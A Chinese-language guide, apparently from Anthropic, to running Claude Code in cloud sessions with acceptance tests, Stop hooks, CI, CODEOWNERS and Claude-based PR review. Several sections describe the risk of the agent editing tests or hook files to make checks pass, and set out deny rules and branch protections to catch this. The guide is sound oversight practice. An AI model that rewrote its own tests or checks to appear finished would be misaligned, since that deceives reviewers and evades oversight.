- 对于私有代码，取消勾选 <strong>Allow package managers</strong>，只列出你需要的域名（你的软件包仓库也要列上），因为[默认列表](https://code.claude.com/docs/en/cloud-environments#default-allowed-domains)上的某些主机，任何人都可以上传内容。

<strong>请注意：</strong>你的 `~/.claude/settings.json` 留在笔记本电脑上，所以云端会话并不知道你告诉过自动模式要信任什么。如果 Claude 需要仓库之外的东西，就直接在提示词里说明，比如「push this to acme/deploy」。

<strong>需要改什么</strong>

1. 打开 [claude.ai/code](https://claude.ai/code)，连接 GitHub，并在你的仓库上安装 Claude GitHub App。
2. 在交给它真正的任务之前，先启动一个只负责配置环境的会话。Claude 会向你展示需要批准的内容，你的密钥则通过一个表单填写，所以它看不到密钥。

```text
Set up a cloud environment for this repo. Install the dependencies and run the tests as they are, without changing, mocking or skipping anything, because a failure tells us what's missing.
Then add what's needed: only the hosts we really use, commands for the setup script, environment variables with test values, and a network secret for every API that needs a real key. Include anything you had to install or start yourself. If you can't change the environment from here, give me the list instead.
```

```caption
为这个仓库配置一个云端环境。按原样安装依赖并运行测试，不要改动、模拟或跳过任何东西，因为失败会告诉我们缺了什么。
然后补上所需的内容：只加我们真正用到的主机、安装脚本所需的命令、填入测试值的环境变量，以及为每个需要真实密钥的 API 添加一个网络密钥。把你自己不得不安装或启动的东西也包含进去。如果你无法从这里修改环境，就改为把清单给我。
```

3. 仔细阅读你批准的内容，尤其是主机。如果 Claude 只给了你一份列表，就自己创建一个环境并把它加进去。
4. 在新会话里再次运行测试，直到得到和笔记本电脑上相同的结果。并关掉它不需要的连接器。

<strong>补充说明</strong>

- 你需要 Pro、Max、Ultra、Team 或 Enterprise 套餐才能使用（Enterprise 取决于你的席位类型）。它不支持 API 密钥、云服务商、零数据保留或客户管理的加密密钥；在 HIPAA 场景下，你的组织必须先完成相关配置。[自行托管的环境](https://code.claude.com/docs/en/self-hosted-environments)（测试版）的工作方式略有不同。
- GitHub、你的连接器（在你自己的环境中）、Anthropic API（用于 Claude Code 自身的请求），以及你的[网络密钥](https://code.claude.com/docs/en/cloud-environments#add-network-secrets)所对应的主机，始终可以访问，即使设为 None 也一样。
- 如果安装脚本失败，从网页、桌面端或手机应用启动的会话仍会照常启动，只是缺少安装失败的那些东西，所以第一次运行时要检查输出。从 CLI 或 Slack 启动时，会话可能会启动失败。另外，只有在安装脚本耗时少于大约五分钟时，结果才会被缓存。
- 在所有套餐上，你都可以向自己的环境添加密钥。在 Team 和 Enterprise 上，如果你不是 Owner，看到的表单会更简短（一个主机，不支持通配符）。只有 Owner 才能向共享环境添加密钥。
- Postgres 这类服务在会话启动时还没有运行，所以我们稍后会在 `scripts/check.sh` 里启动它们。
- 如果仓库上没有安装 GitHub App，`claude --cloud` 会改为上传你的本地仓库，其中包括已跟踪文件的未提交改动。
- 只有当会话只有一个仓库时，你的 deny 规则和 hook 才会一起带过去。它们也不覆盖内置的 GitHub 工具，所以真正阻止合并的是你的分支规则。

## 添加 Claude 必须通过的检查

<strong>第 3 部分（共 4 部分）：检查</strong>

除了安全，我们还得确保 Claude 确实在做正确的事。在场的好处是我们知道工作做得好，因为每一处改动我们都亲眼看过。但如果 Claude 在后台工作几个小时，我们就没有这个保障了，最后我们也不会把每个文件都读一遍。

假设我们让它把认证迁移到一个新 API。Claude 非常擅长理解我们想要什么，但一路上它仍然要做很多小决定。所以，用完全相同的提示词，一次运行可能完成了迁移，却把旧 API 留在了里面。另一次可能完成了迁移，但只覆盖了新的登录。再一次可能完成了迁移，却把所有人都登出了。

![视频截图：一条运行路线依次通过三道检查：acceptance tests（验收测试）、full suite（完整测试套件）和 typecheck（类型检查），最后到达目标。右上角是提示词「Move auth over to the new API」。上方文字：「and it has to pass all of them to get to the goal」（它必须通过所有这些检查才能到达目标）。](../../assets/images/rethinking-claude-code-best-practices/09-video-screenshot.png)

视频：[观看原视频（约 15 秒）](https://claude.dev/media/dc989092f99085a4ec59fb0a2a33fd26d28af49fbda3f8e8946ebab50079d3e9.mp4)

它们看起来都挺合理，所以在过程中加入能判定通过或失败的检查，比如测试、构建或截图，会很有帮助。一次把所有人都登出的运行会在第一道检查上失败，只好另找办法。

### 先写测试

在 Claude 改动任何代码之前，我们可以让它先把「完成」的含义写成验收测试，这些测试会像用户一样检查结果（比如迁移之后人们仍然保持登录）。我们确实应该审查这些测试，但审查它们比最后审查整个改动要简短得多。

你选择哪种测试确实很重要，因为单元测试可能全部通过，而功能却是坏的。Addy 刚刚写过[哪些测试更难被糊弄](https://claude.dev/blog/how-the-claude-code-team-thinks-about-verification/)：

| 测试     | 作用                                                                     |
| -------- | ------------------------------------------------------------------------ |
| 端到端   | 走一遍真实的流程                                                         |
| 基于属性 | 生成大量输入，试图打破某个必须始终成立的性质                             |
| 差分     | 把同样的输入分别发给旧代码和新代码，比较返回结果，非常适合我们这样的迁移 |

### 让 Claude 运行你的应用

除了测试，你还应该让 Claude 启动你的应用，像用户一样点一点、试一试。如果你把这些步骤写进一个叫 `verify` 的 skill，Claude Code 会提醒 Claude 在提交之前照着做。

<strong>试一试：</strong>下次改完之后运行 `/verify`。它[无需任何配置就能使用](https://code.claude.com/docs/en/skills#run-and-verify-your-app)。

<strong>需要改什么</strong>

1. 先从测试开始。这一步在你自己的机器上做，因为你需要马上审查它们。你告诉它的潜在问题越多，比如用户被登出，效果就越好。

```text
We're going to [the change, and why]. Before we change any code, write the tests that tell us when it's done, and put them in [folder].
Focus on what could look fine and still be wrong, like [what you're worried about]. Test real flows from the outside, so any good solution passes. Where the behavior has to stay the same, run generated inputs through today's code and save the results to compare against later.
I'm going to read every test, so keep the set small. Show me which ones fail today and why, and then stop so I can review them.
```

```caption
我们打算[要做的改动，以及原因]。在改动任何代码之前，先写出能告诉我们何时算完成的测试，并把它们放在[文件夹]里。
重点关注那些看起来没问题、实际上却可能出错的情况，比如[你担心的问题]。从外部测试真实流程，这样任何好的解决方案都能通过。对于行为必须保持不变的地方，把生成的输入跑一遍今天的代码，并保存结果，供以后对比。
我会逐个阅读每个测试，所以测试集要小。告诉我哪些测试现在会失败、为什么失败，然后停下来，让我审查。
```

2. 等你满意之后，提交这些测试。然后在你的 `deny` 列表里加上 `Edit(/tests/acceptance/**)` 这样的 Edit 规则，这样 Claude 就不能直接改测试来让它们通过。
3. 让 Claude 编写 `verify` skill，每个仓库写一次（如果还没有，内置的 `/verify` 也会创建一个）：

```text
Write a skill at .claude/skills/verify/SKILL.md that explains how to check a change by really running this project, the way someone would use it. Include the exact commands to install it, start it and get test data in. It has to work in a cloud session, so from a fresh clone, without a screen and with test data only.
For every change, it should go through the part that changed, try something that should fail, and show the output or a screenshot.
Follow it yourself in a fresh clone and fix the steps that don't work. If something in the project is slow or flaky, tell me about it.
```

```caption
在 .claude/skills/verify/SKILL.md 写一个 skill，说明如何通过真正运行这个项目、像使用者那样操作来检查一处改动。写明安装、启动和导入测试数据的确切命令。它必须能在云端会话中使用，也就是从全新克隆开始、没有屏幕、只用测试数据。
对每一处改动，它都应该走一遍改动的部分，尝试一个本应失败的操作，并展示输出或截图。
你自己在一个全新克隆里照着它执行一遍，修好行不通的步骤。如果项目里有什么很慢或不稳定，告诉我。
```

<strong>补充说明</strong>

- 你的沙箱设置不会带到云端会话，所以在那里，某个脚本仍然可能改动这些测试。因此，在合并之前，对那个文件夹和你的提交运行一次 `git diff`，之后再移除这条规则。
- `verify` 终究只是一条指令，所以 Claude 可能会跳过它。

## 在 hook 中运行你的检查

现在我们有了测试，也有了试用应用的办法，但只有 Claude 在说自己完成之前真的运行了它们，这些才有用。最简单的要求方式是写在提示词里：你说明完成是什么样，并让它把实际输出给你看，因为当时你不在场。你也可以设置一个 [`/goal`](https://code.claude.com/docs/en/goal)，之后每一轮结束时，都会有一个模型检查 Claude 是否达到了目标。

但同样，写提示词并不能保证模型会照做，而且在长会话里，经过一次上下文压缩，你的指令可能会丢失。所以，对于<em>必须</em>运行的检查，你应该使用 [hook](https://code.claude.com/docs/en/hooks)，它们其实就是 Claude Code 在某个特定时点运行的脚本。在这方面，hook 给了你很大的控制权，因为由你决定它们何时运行、检查什么。比如，你可以设置一个 hook，在 Claude 每次编辑文件时运行你的 linter，或者设置一个 hook，在它想要停下时运行你的测试。

如果这些测试失败，Claude 会看到还有什么没修好，然后回去修复。

<strong>延伸阅读：</strong>文档[比较了 `/goal` 和 Stop hook](https://code.claude.com/docs/en/goal#compare-ways-to-keep-a-session-running)，并介绍了如何[写好一个条件](https://code.claude.com/docs/en/goal#write-an-effective-condition)。

下面这个配置放在仓库的 `.claude/settings.json` 里，每次 Claude 想要停下时都会运行一个脚本：

```json
{
  "hooks": {
    "Stop": [
      {
        "hooks": [
          {
            "type": "command",
            "command": "bash",
            "args": ["${CLAUDE_PROJECT_DIR}/.claude/hooks/on-stop.sh"]
          }
        ]
      }
    ]
  }
}
```

这个脚本的退出码决定接下来会发生什么：

| 退出码         | 会发生什么                                                                                                  |
| -------------- | ----------------------------------------------------------------------------------------------------------- |
| 0              | 你的检查通过了，所以 Claude 可以停下                                                                        |
| 2              | 你的检查失败了。Claude 还不能停下，于是它读取 stderr 上的内容，然后重试                                     |
| 1 或其他任何值 | Claude Code 会认为是 hook 本身坏了，而不是你的检查没通过。你会收到一条错误提示，Claude 则直接结束，不会重试 |

测试失败时，通常会以 1 退出，但由于 Claude Code 会把这当作 hook 坏了，Claude 就会直接结束。所以你必须自己把它转换成退出码 2，并把输出发送到 stderr，这样 Claude 才能看到哪里失败了：

```shell
#!/bin/bash
# .claude/hooks/on-stop.sh
cd "$CLAUDE_PROJECT_DIR" || exit 2

# If the tests fail, show Claude why and send it back
npm test >&2 || { echo "Tests failed"; exit 2; }
```

![视频截图：上下两条运行路线，分别对应 Stop hook 中的退出码。exit 1 那条在「your tests, in a Stop hook」处失败并标了红叉，终点「done」是灰色方块，下方红字写着「still failing」（仍然失败）。exit 2 那条在同一处通过，终点「done」也通过。上方文字：「and it only finishes once the tests pass」（只有测试通过后它才会结束）。](../../assets/images/rethinking-claude-code-best-practices/10-video-screenshot.png)

视频：[观看原视频（约 11 秒）](https://claude.dev/media/24a21a9989968e043cdd230338717941834d08e1bb2aca6730cb9aca3a615f55.mp4)

对于长会话，你可能想检查的不只是测试。你可以原样复制下面这个脚本，再把你自己的测试、构建或 lint 命令放进 `scripts/check.sh`。

```shell
#!/bin/bash
# .claude/hooks/on-stop.sh

# Only do this in a cloud session
[ "$CLAUDE_CODE_REMOTE" = "true" ] || exit 0
cd "$CLAUDE_PROJECT_DIR" || exit 2

# Your checks pass, so Claude can stop
bash scripts/check.sh >&2 && exit 0

# They don't, so send Claude back
echo "Checks failed"
exit 2
```

它只在云端会话中运行检查，因为 hook 在沙箱外运行。在你自己的机器上，你的测试又可以触及一切了。

为了确保一项永远无法通过的检查不会让会话长时间空耗，你可以请 Claude 把脚本写成在三次尝试后放弃（[我们团队也是这样做的](https://claude.dev/blog/how-the-claude-code-team-thinks-about-verification/)）。不过这也意味着，失败的代码仍然可能绕过这个 hook，所以合并之前，总是值得再运行一次你的检查。

<strong>试一试：</strong>运行 `/hooks`，看看 Claude Code 是否识别到了它。如果它的行为不符合预期，先用 `claude --debug` 启动并[查看日志](https://code.claude.com/docs/en/hooks#debug-hooks)。这里还有[更多示例](https://code.claude.com/docs/en/hooks-guide)。

<strong>需要改什么</strong>

1. 让 Claude 编写你的 `scripts/check.sh`。Claude 每次结束一轮时它都会运行，所以要保持快速。

```text
Write scripts/check.sh with the checks that have to pass before a PR, including the tests in [folder]. Look at our CI and README for the commands.
It runs on Ubuntu, in cloud sessions and in CI, from a fresh clone. So install dependencies and start services, but only when that's needed. Run every check, end with a short list of what failed, and exit with an error if anything did.
It runs often, so leave out what takes more than [two minutes] and tell me what you left for CI.
```

```caption
编写 scripts/check.sh，包含 PR 之前必须通过的检查，包括[文件夹]里的测试。到我们的 CI 和 README 里找这些命令。
它会在 Ubuntu 上、在云端会话和 CI 中、从全新克隆开始运行。所以要安装依赖、启动服务，但只在需要时才这样做。运行每一项检查，最后列出一份简短的失败清单，只要有任何一项失败，就以错误退出。
它会经常运行，所以去掉耗时超过[两分钟]的内容，并告诉我你留给了 CI 哪些检查。
```

2. 把 hook 和 `on-stop.sh` 复制到你的仓库里，并把 `Edit(/.claude/hooks/**)`、`Edit(/.claude/settings*.json)` 和 `Edit(/scripts/check.sh)` 加到你的 `deny` 列表。
3. 在 `prompt.txt` 里写好你的提示词，说明完成是什么样：

```text
[What needs to happen, why, and what's out of scope.]
You're done when scripts/check.sh passes, including the tests in [folder]. Those tests check the work, so solve the real problem and not just the cases they cover.
I won't be around, so make the small decisions yourself and commit as you go. If you can't reach something you need or a test looks wrong, push what you have and tell me what's blocking you.
Open a PR with how you tested it and the output, the decisions you made, the risk, and how to revert it. Leave the merge to me.
```

```caption
[需要做什么、为什么，以及哪些不在范围内。]
当 scripts/check.sh 通过时，包括[文件夹]里的测试，你就算完成了。这些测试是用来检查工作的，所以要解决真正的问题，而不只是它们覆盖的那些情况。
我不在旁边，所以小决定你自己做，并随时提交。如果你无法获取需要的东西，或者某个测试看起来有问题，就推送你已有的成果，并告诉我是什么阻碍了你。
开一个 PR，写明你是如何测试的以及输出结果、你做了哪些决定、有什么风险，以及如何回退。合并交给我。
```

4. 现在你可以提交所有内容，推送到一个新分支，然后运行 `claude --cloud "$(cat prompt.txt)"`。第一次运行时，值得故意弄坏一个测试，这样你就能看到 hook 把 Claude 打回去。

<strong>补充说明</strong>

- 务必保留最后那句 `echo`。如果 stdout 为空，而 stderr 显示「no such file」（你的测试也可能打印这句话），Claude Code 会以为脚本本身不存在。
- hook 在十分钟后会被取消，之后 Claude 就可以直接停下。所以如果你的检查耗时更长，可以在 `args` 旁边加上以秒为单位的 `timeout`，或者把慢的检查移到 CI。

## 在每个 PR 上运行同一套 CI

现在我们有了一个不需要我们参与每一步的会话，自然就可以再多启动几个。它们各有各的机器，所以并不是都在同一个文件夹里工作。

但即使在这里，每个会话仍然由我们来启动，最重要的还是把 CI 准备好。这些会话最终都会开一个 PR。你的 CI 会对其中每一个运行相同的检查，不管那个会话是怎么配置的，也不管 Claude 一路上做了什么决定。

如果你开启了[自动修复](https://code.claude.com/docs/en/claude-code-on-the-web#auto-fix-pull-requests)，Claude 就能看到其中某项检查失败（或有人留下评审评论），然后回去修复，这样你就不必把评审时间花在本可以由检查发现的问题上。

![视频截图：六个云端会话，分别是 docs sweep、settings copy、flaky auth test、cold start crash、auth migration 和 billing retry，每个都已完成并通过检查。右侧每个会话都开出一个 PR，并经过标有 CI 的绿色检查，全部为绿色。上方文字：「and nothing merges until it's green」（在变绿之前，什么都不会合并）。](../../assets/images/rethinking-claude-code-best-practices/11-video-screenshot.png)

视频：[观看原视频（约 9 秒）](https://claude.dev/media/8b0e5064b19d5868b5672cf25d121cebf145f812bec456cedcba720e74370c8b.mp4)

### 保护你的检查

但既然 Claude 能编辑我们的代码，它也能编辑我们的测试。我们可能会遇到这样的情况：Claude 为了让测试通过而修改测试。为了确保这样的改动不会在无人察觉的情况下被合并，你可以添加一个 CODEOWNERS 文件，它规定哪些文件的改动必须由谁批准：

```text
# .github/CODEOWNERS
/.github/            @your-org/your-team
/.claude/            @your-org/your-team
/scripts/check.sh    @your-org/your-team
/tests/acceptance/   @your-org/your-team
/package.json        @your-org/your-team
/tsconfig.json       @your-org/your-team
```

请注意，只有当你的分支规则要求这项评审时，它才会阻止合并。如果没有，GitHub 不会阻止 Claude 合并一个已经变绿的 PR。

你的 CI 也会在 Claude 一推送时就运行，而且它可以访问你仓库的密钥。所以，如果你在那里放了部署密钥，应该把它们移到一个只有默认分支才能使用的 GitHub environment 里。

<strong>延伸阅读：</strong>GitHub 文档对[代码所有者](https://docs.github.com/en/repositories/managing-your-repositorys-settings-and-features/customizing-your-repository/about-code-owners)、[规则集](https://docs.github.com/en/repositories/configuring-branches-and-merges-in-your-repository/managing-rulesets/about-rulesets)和 [environment](https://docs.github.com/en/actions/how-tos/deploy/configure-and-manage-deployments/manage-environments) 有更多介绍。

<strong>需要改什么</strong>

1. 你希望 CI 在每个 PR 上运行 `scripts/check.sh`，而且你需要那个 CODEOWNERS 文件。这两样 Claude 都可以帮你写：

```text
Add a GitHub Actions workflow that runs scripts/check.sh on every PR, plus the checks we left out because they're slow. Don't put the job behind a condition, and don't give it any deploy secrets.
Then write .github/CODEOWNERS with every file that decides what passes, owned by [team]. Show me both, and tell me the name of the job I should require.
```

```caption
添加一个 GitHub Actions 工作流，在每个 PR 上运行 scripts/check.sh，再加上我们因为太慢而没有放进去的检查。不要给这个任务加条件，也不要给它任何部署密钥。
然后编写 .github/CODEOWNERS，列出所有决定什么算通过的文件，由[团队]负责。把两者都给我看，并告诉我应该要求哪个任务的名称。
```

2. 合并之后，你可以通过要求 PR、你的 CI 任务和代码所有者的评审来保护默认分支。Claude 是以你的身份推送的，所以要确保这对管理员也生效。如果你是独自工作，无法批准自己的 PR，那么可以跳过评审这一项，前提是合并不会自动触发部署。
3. 为了确认生效，开一个测试失败的 PR，看看你是不是真的无法合并它。
4. 你可以为单个 PR 开启自动修复，在 <strong>Changes</strong> 卡片的 ⋯ 菜单里开启，或者在那个分支上用 `/autofix-pr`，除非在你的仓库里一条评论就能触发部署。

<strong>补充说明</strong>

- 既然都到这一步了，你还应该要求分支保持最新、在有新提交时撤销已有的批准，并把你自己从绕过名单中移除。其他任何会触发部署的分支也一样。
- 任何有写入权限的人都可以设置状态，所以一定要按名称要求那个任务，并把它固定为 GitHub Actions。被跳过的任务也算通过，所以不要把它放在某个条件之后。
- 自动修复会用你的 GitHub 账号回复评论，不过它会注明这些回复是 Claude Code 写的。
- 如果你的仓库是私有的，分支规则、代码所有者和 environment 都需要付费的 GitHub 套餐。

## 让 Claude 先评审每个 PR

但 CI 只能发现你为之写了检查的问题。其余的部分，过去我们会自己评审，但没有人能读完几十个会话产出的每一行代码。

[在我们团队](https://claude.dev/blog/solving-code-review-at-anthropic/)，每个 PR 都会先由 Claude 评审。这是一个不同于写代码那个会话的会话，所以它带着全新的上下文来评审，而且另有一组 Agent 会复核它发现的每一个 bug。

![视频截图：三个 PR：docs sweep、flaky auth test 和 auth migration，都已通过 CI 和 Claude 评审。在 people（人员）一栏，docs sweep 标为 low risk（低风险），没有人员审查；flaky auth test 需要一个人审查；auth migration 需要两个人审查，三者最后都已合并。auth migration 下方是 Claude 的一条评审意见：「src/mobile/login.ts:42 This still calls v1, and no test covers it」（这里仍然调用 v1，而且没有测试覆盖），状态为 Fixed（已修复）。上方文字：「Then how many people look at it depends on the risk」（之后有多少人来看，取决于风险）。](../../assets/images/rethinking-claude-code-best-practices/12-video-screenshot.png)

视频：[观看原视频（约 12 秒）](https://claude.dev/media/144144a9744b029c84ddaf33f4cf6f441f74959fb8efcb868bfb71a44cd629af.mp4)

所以，对于你自己的仓库，针对受信任的作者，可以是这样安排：

| 时机       | 会发生什么                                      | 如何设置                                                                                                                                   |
| ---------- | ----------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------ |
| PR 之前    | Claude 运行检查和应用，差异会得到一次全新的评审 | `scripts/check.sh`、`verify` 和 `/code-review`                                                                                             |
| PR 上      | Claude 查找 bug，并在相应的代码行上评论         | [Code Review](https://code.claude.com/docs/en/code-review) 或 [GitHub Action](https://code.claude.com/docs/en/github-actions)              |
| 安全       | 单独做一次只针对安全的评审                      | `/security-review` 或 [Action](https://support.claude.com/en/articles/11932705-automated-security-reviews-in-claude-code)，用于你信任的 PR |
| 发现的问题 | 修复，或说明理由后关闭                          | 自动修复或 `/ship`，以及分支规则                                                                                                           |
| 批准       | 不需要人、一个人或两个人                        | 分支规则和代码所有者                                                                                                                       |

<strong>试一试：</strong>你可以在任何套餐上，对当前正在处理的分支运行 `/code-review`。文档也[比较了不同的评审方式](https://code.claude.com/docs/en/code-review#compare-ways-to-get-a-review)。

### 告诉评审者什么重要

那个评审者还不了解你的代码里什么重要，所以你可以在一份 [`REVIEW.md`](https://code.claude.com/docs/en/code-review-customize) 里告诉它。这份文件应该由代码的负责人来写，而且真的不必很长：

```text
# Review instructions

Failure in this repo means [the worst thing a bug can cause here,
like "someone sees another user's data"]. That's always Important.

- A claim about behavior needs a file and a line as evidence.
- If a bug is part of a pattern, say so, so every case gets fixed.
- When [this part] changes, check [what broke there last time].
- Skip lockfiles, generated code, and anything CI already checks.
- Style and naming are a Nit. Report five of those at most.
```

```caption
# 评审说明

在这个仓库里，失败意味着[这里的 bug 可能造成的最严重后果，
比如「有人看到了另一个用户的数据」]。这种情况一律算 Important。

- 关于行为的说法，需要给出文件和行号作为证据。
- 如果某个 bug 属于一种模式，请说明，这样每一处都能修好。
- 当[这一部分]发生变化时，检查[上次那里出过什么问题]。
- 跳过锁文件、生成的代码，以及 CI 已经检查的任何内容。
- 风格和命名问题算 Nit。这类问题最多报告五个。
```

务必保留最后一行。一个小毛病你可以置之不理，但 Claude 会去修它，于是又多一次提交、又多一轮评审，如此循环。我们有一个 PR 曾在一夜之间[经历了五十多轮](https://claude.dev/blog/solving-code-review-at-anthropic/)评审和修复。

<strong>请注意：</strong>Code Review 再次评审一个 PR 时，现在会聚焦于改动的部分。如果你自己搭建评审者，也应该让它这样做，并限制评审轮数。

### 决定你要评审什么

我们自己还要评审多少，取决于风险。在我们团队，针对受信任的作者，是这样安排的：

| 改动                       | 评审的人数                               |
| -------------------------- | ---------------------------------------- |
| 较小的改动，比如文档或文案 | 不需要人，只要自动化评审和安全检查都通过 |
| 普通的产品改动             | 一个人，可以是发起提示的那个人           |
| 风险最高的改动             | 两个人                                   |

你不会希望由作者来决定属于哪一类，否则一个高风险的改动可能会跳过那道评审。所以，也把你的高风险路径列进 CODEOWNERS。

<strong>试一试：</strong>你可以翻看最近合并的十个 PR，看看它们分别属于这三类中的哪一类。风险最高的那些 PR 里的文件，很适合作为这份名单的起点。

把一个 PR 看作三份独立的工作会有帮助。这三份工作 Claude 都能帮你，但理想情况下，你不会希望写代码的那个 Agent 来评审或批准自己的工作。所以，你应该这样分工：

1. <strong>由一个全新的 Agent 发现问题</strong>，因为它没有写过这些代码。
2. <strong>由负责这个 PR 的 Agent 修复问题</strong>，因为它掌握上下文。
3. <strong>由你的规则决定 PR 能否合并</strong>，因为这些规则是你在这个 PR 出现之前就写好的。

### 处理 PR 开启后返回的问题

即使这一切都配置好了，PR 开启之后仍有一段工作要做。某项检查失败了，或者评审意见来了，总得有人回头处理。所以，如果你在自己的机器上工作，改完之后直接运行 `/ship` 就行。

Claude 随后会开启 PR，用 `/code-review` 评审它，并处理返回的任何问题，比如失败的检查、合并冲突或团队成员的评论。不过它是在你自己的会话里做这些的，所以你的笔记本电脑必须保持唤醒，你也必须停留在那个分支上。而哪些改动真正能合并，仍然由你的分支规则决定，所以这一点没有变化。

如果你想让整个团队都用上，管理员也可以通过 [Claude Ship](https://code.claude.com/docs/en/claude-ship) 为一个 GitHub 仓库开启它，它覆盖的正是这三份工作。Code Review 负责发现问题，PR Steward（测试版）负责处理问题（它被设计为不批准也不合并），Claude Approvals（测试版）则可以根据仓库里的策略文件进行批准。

<strong>请注意：</strong>这适用于 Team 和 Enterprise，PR Steward 和 Approvals 目前是测试版。Ship 按 token 计费，所以请先设置消费上限。Approvals 先以观察模式启动，这样在让它批准任何东西之前，你可以先看看它会怎么做；那份策略文件也要放进 CODEOWNERS。确保策略里有一条规则点名 Code Review，否则你的自动评审会停止。如果你的策略使用 Claude 的评审，那么即使在观察模式下，这项评审仍然会计费。

<strong>需要改什么</strong>

1. 你可以先只在一个仓库上启用评审者。GitHub Action 是个简单的办法，运行 `/install-github-app` 并选择评审工作流即可。这会把你的 token 保存为仓库密钥，所以它的暴露程度和你其他的 CI 密钥一样。如果你用的是 Team 或 Enterprise，也可以由 Owner 改为开启 Code Review，它从用量额度中扣费，所以你应该设置消费上限。
2. 然后合并你的 `REVIEW.md`，并把它加进 CODEOWNERS。Claude 的评审本身不会阻止合并，所以你还应该要求所有讨论都已解决。
3. 对于较大的改动，你也可以在 PR 开启之前就先拿到一次评审。这会消耗更多套餐额度，所以对小改动不太值得。你可以把这段加到你的 `prompt.txt` 里：

```text
Before you open the PR, give one subagent the task and the diff, and have it report everything it finds using the REVIEW.md on our default branch. Then have one more check those findings against the code.
Fix the ones that hold up, and list the rest in the PR with the reason. One round is enough.
```

```caption
在开 PR 之前，把任务和差异交给一个子 Agent，让它按照我们默认分支上的 REVIEW.md 报告它发现的所有问题。然后再让一个子 Agent 对照代码核实这些发现。
修复那些确实成立的问题，其余的连同理由一起列在 PR 里。一轮就够了。
```

4. 有些 bug 仍然会漏过去，所以每隔几周，你可以让 Claude 把它们变成规则。这一条必须在你自己的机器上运行，因为 `gh pr` 在云端无法使用：

```text
I want to stop the same bugs from getting through twice. Use gh to go through the review comments and reverts on our last 50 merged PRs, and find the problems that came up in at least two of them.
For each one that CI or REVIEW.md doesn't cover yet, propose a test or a lint rule, or one line for REVIEW.md if those can't catch it. Link the PRs, and just give me the list for now.
```

```caption
我想避免同样的 bug 漏过去两次。用 gh 查看我们最近 50 个已合并 PR 的评审评论和回退记录，找出至少在其中两个 PR 里出现过的问题。
对每一个 CI 或 REVIEW.md 尚未覆盖的问题，提议一个测试或一条 lint 规则；如果这些都抓不住，就为 REVIEW.md 提议一行。附上相关 PR 的链接，现在只把清单给我。
```

<strong>补充说明</strong>

- 在这些评审者中，Code Review 和 `/code-review` 会自己读取 `REVIEW.md`（读取的是已合并的版本，所以 PR 无法修改自己的规则）。Action 不会。在 Code Review 中，让评审变宽松的内容，比如限制小毛病的数量，只有在你的默认分支受到保护时才生效（规则集只有在限制更新，或者要求一项会被新提交撤销、或发生在最后一次推送之后的批准时，才算数）。
- Claude 也可以以你的身份解决讨论，所以值得看一看那些没有修复就被关闭的讨论。
- 如果你没看到 `/ship`，先更新 Claude Code。它计入常规的 Claude Code 用量，并且不包含 Approvals。如果 PR 已经开启，`/steward` 只负责盯着后续的那部分工作。`/ship` 还会提交你尚未提交的改动（在公开仓库中不会），并以你的身份运行测试，所以请先检查 `git status`，并且只在你信任所有有权合并的人时使用它。

## 让一个会话启动其他会话

<strong>第 4 部分（共 4 部分）：调度</strong>

还有一件事你仍然要自己做，那就是启动所有这些会话。这已经是一个相当不错的状态了。你仍然完全掌控启动什么，以及何时判定一项任务完成。

另一个变化是，你也不必亲自启动所有这些会话了。取而代之的是一个主会话，它其实就是一个调度者。你告诉它需要做什么，它把任务拆开，为每项任务启动一个会话，并跟踪返回的结果。于是，你不必和八个会话对话，只和一个对话就够了。

![视频截图：左侧是 main session（主会话），里面写着「Move auth over, fix the flaky test, and update our deps and the docs.」（迁移认证、修复不稳定的测试，并更新我们的依赖和文档），以及「All of them passed CI, ready for review.」（它们都通过了 CI，可以评审了）。主会话分出四个云端线程：auth migration、flaky auth test、dependencies 和 docs sweep，每个都已完成并通过右侧的 CI 检查，最右边是 you（你）在评审。上方文字：「and then you review what comes out」（然后由你评审产出的结果）。](../../assets/images/rethinking-claude-code-best-practices/13-video-screenshot.png)

视频：[观看原视频（约 15 秒）](https://claude.dev/media/63d7e0150e5928bb898663d2846f260207998ce98d72c5a7b60c8039ca05220c.mp4)

在 [Claude Code Projects](https://code.claude.com/docs/en/claude-projects) 这类功能里，你已经能看到这种模式。在那里，主会话叫作<strong>协调者</strong>，它为每项任务启动一个<strong>线程</strong>。默认情况下，线程在云端自己的机器上运行，准备好后回报结果，并继续关注它的 PR。主会话看到的是这些回报，而不是每一步。

<strong>请注意：</strong>Projects 目前是测试版，仍在逐步推出。如果你还没有，可以[加入候补名单](https://claude.com/form/projects)（在 Team 和 Enterprise 上，请 Owner 开启），或者每项任务运行一次 `claude --cloud`。你的 deny 规则和 hook 在那里甚至也能生效，只是主会话仍然得由你自己来当。

有了这样的配置，你也不再为每个会话写提示词了。你只需写一次在这里工作是怎么进行的，之后只说明需要做什么，以及 Claude 无法从代码中得知的事情。比如：

```text
Move the web app off the v1 API, it shuts down next month. We're done when nothing in there calls v1 anymore and there's a test that shows people stay logged in. Leave the mobile routes alone for now, and remember that for later threads.
```

```caption
把 web 应用从 v1 API 迁移出去，它下个月就要停用了。当里面没有任何地方再调用 v1，并且有一个测试证明用户仍保持登录时，就算完成。移动端路由暂时不要动，并记住这一点，留给之后的线程。
```

这就是全部的提示词。Claude 会自己想办法拆分任务，启动线程并跟踪它们。从那以后，这就是一场持续的对话，有什么事随时发过去就行。

另一个好处是，在这种配置下我们不必管理上下文，因为它是自动完成的。所以我们不用再考虑什么时候压缩或清空上下文。但由此产出的 PR 仍然要经过同一套 CI，所以这一点没有变化。

### 检查线程能从你的仓库获得什么

但我们刚刚配置的东西，并不是都会带过去。云端线程不会读取仓库里的 `.claude/settings.json`，所以在这里，真正要兜底的是你的 CI 和评审：

|                           | 你的机器 | 云端会话，单个仓库         | 云端的 Project 线程 |
| ------------------------- | -------- | -------------------------- | ------------------- |
| 根目录的 CLAUDE.md        | 是       | 是                         | 是                  |
| 自动模式                  | 默认开启 | 通常开启，但请查看下拉菜单 | 默认开启            |
| 仓库里的 deny 规则和 hook | 是       | 是                         | 否                  |
| 仓库里的 skill            | 是       | 是                         | 通常会              |
| PR 上的 CI                | 是       | 是                         | 是                  |

每个线程都会拿到你的项目指令，所以那里很适合写下你在判定某件事完成之前自己会检查的内容。只是要记住，它终究只是提示词，不会被强制执行。

<strong>延伸阅读：</strong>文档列出了[线程会从你的仓库读取哪些内容](https://code.claude.com/docs/en/claude-projects#what-threads-pick-up-from-your-repositories)的完整清单。如果你想让 Claude 以不同的方式运行项目，可以[直接告诉它](https://code.claude.com/docs/en/claude-projects#tune-how-claude-runs-a-project)。

### 按计划或事件启动会话

